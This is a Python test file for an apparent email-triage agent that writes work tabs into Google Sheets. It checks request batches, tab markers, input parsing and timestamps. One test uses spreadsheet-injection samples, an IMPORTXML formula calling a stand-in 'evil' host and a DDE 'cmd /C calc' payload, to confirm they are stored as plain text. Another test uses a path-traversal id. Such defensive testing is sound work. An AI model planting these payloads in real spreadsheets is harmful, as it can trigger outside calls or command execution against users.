        [{"startIndex": 0, "format": {"bold": False, "foregroundColor": ink}}],     # No reply yet. Chase them ...
        [{"startIndex": 0, "format": {"bold": False, "foregroundColor": quiet}}],   # Nothing for you until ...
        [{"startIndex": 0, "format": {"bold": False, "foregroundColor": quiet}}],   # Nothing is asked of you.
    ]
    assert _rect(midnight)["fields"].endswith("userEnteredFormat.borders"), "Midnight's writer: the hairlines"


def test_a_work_tab_is_written_whole_as_text_with_her_filter_cleared_and_the_link_a_run():
    hostile = _conv("h", '=IMPORTXML("http://evil")', action="+cmd|' /C calc'!A0")
    grid = wk.content(wk.view([hostile], local=WK_NOW), local=WK_NOW, reading=False, by_words=True, tab="Hiring")
    requests = wk.content_requests(912, grid, stamp="Updated Tue 8 Dec at 12:00 pm (GMT+5:30)")
    assert requests[0] == {"clearBasicFilter": {"sheetId": 912}}
    sw._views_only(requests, {912})
    sw._raw_only(requests, what="a view")
    rows = _rect(requests)["rows"]
    assert len(rows) == wk.LAST_ROW, "the whole rectangle, every write"
    assert rows[3]["values"][2]["userEnteredValue"] == {"stringValue": '=IMPORTXML("http://evil")'}
    assert rows[3]["values"][6]["userEnteredValue"] == {"stringValue": "Open email"}
    assert rows[0]["values"][6]["userEnteredValue"] == {"stringValue": "Updated Tue 8 Dec at 12:00 pm (GMT+5:30)"}


def test_a_work_tab_is_made_whole_in_one_batch_marker_last_with_no_colour_and_no_formula():
    meta = _focus_meta(("agentos.a12.work.t_old", "712500"))
    requests = wk.creation_requests(meta, "t_old", "Hiring", sheet_id=712501, index=6)
    kinds = [next(iter(r)) for r in requests]
    assert kinds[0] == "deleteDeveloperMetadata", "the marker of the tab she deleted goes first"
    assert kinds[1] == "addSheet" and kinds[-1] == "createDeveloperMetadata"
    props = requests[1]["addSheet"]["properties"]
    assert (props["sheetId"], props["title"], props["index"]) == (712501, "Hiring", 6)
    assert props["gridProperties"] == {"rowCount": sl.WORK_GRID_ROWS, "columnCount": 7, "frozenRowCount": 3}
    assert "tabColorStyle" not in props, "blue marks only the tab to open first"
    assert requests[-1]["createDeveloperMetadata"]["developerMetadata"] == {
        "metadataKey": "agentos.a12.work.t_old", "metadataValue": "712501",
        "location": {"spreadsheet": True}, "visibility": "DOCUMENT"}
    sw._raw_only(requests, what="a work tab")
    assert not any("=" in str((c.get("userEnteredValue") or {}).get("formulaValue", ""))
                   for r in requests for row in (r.get("updateCells") or {}).get("rows", []) for c in row["values"])
    protected = next(r["addProtectedRange"]["protectedRange"] for r in requests if "addProtectedRange" in r)
    assert protected["warningOnly"] is True and protected["range"] == {"sheetId": 712501}
    header = next(r["updateCells"] for r in requests if "updateCells" in r)["rows"][2]["values"]
    assert [c["userEnteredValue"]["stringValue"] for c in header] == list(sl.WORK_HEADERS)
    wraps = [r["repeatCell"]["cell"]["userEnteredFormat"].get("wrapStrategy") for r in requests
             if "repeatCell" in r and r["repeatCell"]["range"].get("startRowIndex") == sl.FOCUS_FIRST_ROW - 1
             and r["repeatCell"]["range"].get("endColumnIndex", 0) - r["repeatCell"]["range"].get("startColumnIndex", 0) == 1]
    assert wraps[-7:] == list(sl.WORK_COLUMN_WRAPS) and sl.WORK_COLUMN_WRAPS[-1] == "CLIP" \
        and sl.WORK_COLUMN_WRAPS[1:6] == ("WRAP",) * 5, "everything wraps but the link"


def test_whose_work_tab_it_is_is_decided_by_its_marker_then_by_any_tab_of_that_title():
    tabs = {"Inbox": 0, "Hiring (mine)": 712500, "Payroll": 9}
    meta = _focus_meta(("agentos.a12.work.t_a", "712500"), ("agentos.a12.work.t_b", "712600"))
    assert wk.standing(meta, tabs, "t_a", "Hiring") == ("ours", 712500, "Hiring (mine)"), \
        "the agent's whatever she called it"
    assert wk.standing(meta, tabs, "t_b", "Billing") == ("deleted", None, ""), "marker, no tab: she deleted it"
    assert wk.standing(meta, tabs, "t_c", "payroll ") == ("claimed", None, ""), "a tab of hers, in any case"
    assert wk.standing(meta, tabs, "t_c", "Act within 3 days") == ("claimed", None, ""), "the agent's own names"
    assert wk.standing(meta, tabs, "t_c", "Dashboard") == ("claimed", None, "")
    assert wk.standing(meta, tabs, "t_c", "Vendors") == ("absent", None, "")
    assert wk.marked(meta, tabs) == {"t_a": ("ours", 712500), "t_b": ("deleted", None)}
    taken = {0, 9, 712500}
    assert wk.free_sheet_id(taken, meta) == 712501
    assert wk.free_sheet_id({0}, meta) == 712501, "712500 is still named by a marker"
    busy = _focus_meta(("agentos.a12.worktree", "712501"), ("agentos.a12.work.t_a", "712500"))
    assert wk.free_sheet_id({0}, busy) == 712502, "clear of every id any agentos.a12.* marker names"


def test_the_panel_list_is_read_with_defaults_and_a_bad_entry_names_no_tab():
    doc = {"tabs": {"items": [
        {"id": "t_aaaaaaaaaa", "name": "Hiring", "about": "Interviews", "key": "k1", "state": "being_made"},
        {"id": "t_bbbbbbbbbb", "name": "Mine", "key": None, "state": "ours"},
        {"id": "t_aaaaaaaaaa", "name": "Again", "state": "ours"},      # a repeated id
        {"id": "bad id/../x", "name": "Hack", "state": "ours"},        # not an id
        {"id": "t_cccccccccc", "name": "   ", "state": "ours"},        # no name
        "junk",
    ]}}
    items = wk.items_of(doc)
    assert [(i.id, i.name, i.source, i.key, i.state, i.order) for i in items] == [
        ("t_aaaaaaaaaa", "Hiring", "suggested", "k1", "being_made", 0),
        ("t_bbbbbbbbbb", "Mine", "own", None, "ours", 1)]
    assert wk.items_of({}) == [] and wk.items_of({"tabs": {"items": "x"}}) == []
    assert wk.record_of({"work_tabs": {"t_x": {"state": "ours"}}}, "t_x") == {"state": "ours"}
    assert wk.record_of({"work_tabs": "x"}, "t_x") == {}
    assert _item("t", "  Client   billing  ").title == "Client billing"


def test_the_paused_stamp_says_since_when_it_was_last_updated():
    assert wk.paused_text(datetime(2026, 12, 8, 15, 40, tzinfo=sl_triage.TEAM_TIMEZONE)) == (
        "Paused: not updated since Tue 8 Dec at 3:40 pm (GMT+5:30). Turn it back on in Inbox Triage in Agent Hub.")
    assert wk.paused_text(None) == sl.WORK_PAUSED_NEVER


def test_a_conversation_carries_its_subjects_the_other_sides_address_and_when_they_last_wrote():
    them = _ft_mail("a", 3)
    them = _dc.replace(them, subject="Paralegal search", sender='"Riya" <riya@acme.example>')
    me = _dc.replace(_ft_mail("b", 2), subject="Re: Paralegal search - shortlist", from_me=True,
                     sender="her@firm.com")
    again = _dc.replace(_ft_mail("c", 1), subject="RE: paralegal SEARCH", sender='"Dev" <dev@acme.example>')
    process = _only(them, me, again)
    assert process.subjects == ("Paralegal search", "Paralegal search - shortlist"), \
        "distinct, reply prefixes off, case ignored, oldest first"
    assert process.counterpart_address == "dev@acme.example"
    assert process.inbound_at == again.received_at
    many = [_dc.replace(_ft_mail(f"m{i}", 1), subject=f"Topic {i}") for i in range(30)]
    assert len(_only(*many).subjects) == wt.ROUTING_SUBJECTS_MAX
